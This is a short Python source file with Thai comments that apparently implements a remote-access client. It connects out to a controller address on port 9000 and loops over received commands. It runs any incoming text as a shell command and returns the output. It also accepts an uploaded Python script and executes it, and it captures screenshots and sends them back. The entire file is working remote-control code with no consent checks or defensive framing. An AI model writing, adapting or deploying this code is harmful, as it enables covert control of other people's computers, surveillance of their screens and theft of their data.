import socket
import subprocess
import os
import pyautogui

SERVER_IP = ""  # IP เครื่องควบคุม
PORT = 9000

client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect((SERVER_IP, PORT))
print("[+] Connected to controller")

while True:
    cmd = client.recv(1024).decode()
    if not cmd:
        break

    print(f"[Command] {cmd}")

    if cmd.lower() == "exit":
        client.send(b"Goodbye")
        break

    elif cmd.lower() == "send_script":
        # รับขนาดไฟล์ก่อน
        size_info = client.recv(1024).decode()
        filesize = int(size_info)
        client.send(b"OK")

        # รับโค้ด script
        data = b""
        while len(data) < filesize:
            chunk = client.recv(4096)
            if not chunk:
                break
            data += chunk

        # บันทึกไฟล์
        filename = "remote_script.py"
        with open(filename, "wb") as f:
            f.write(data)

        # รันสคริปต์
        try:
            result = subprocess.getoutput(f"python {filename}")
            client.send(result.encode() if result else b"(no output)")
        except Exception as e:
            client.send(f"Error executing script: {e}".encode())

    elif cmd.lower() == "screenshot":
        try:
            i = 1
            while os.path.exists(f"screenshot_{i}.png"):
                i += 1
            filename = f"screenshot_{i}.png"
            img = pyautogui.screenshot()
            img.save(filename)

            filesize = os.path.getsize(filename)
            client.send(str(filesize).encode())
            ack = client.recv(2)

            with open(filename, "rb") as f:
                client.sendall(f.read())
            print(f"[+] Sent {filename}")

        except Exception as e:
            client.send(f"Error: {e}".encode())

    else:
        # คำสั่งทั่วไป
        result = subprocess.getoutput(cmd)
        client.send(result.encode())

client.close()
print("[*] Disconnected")
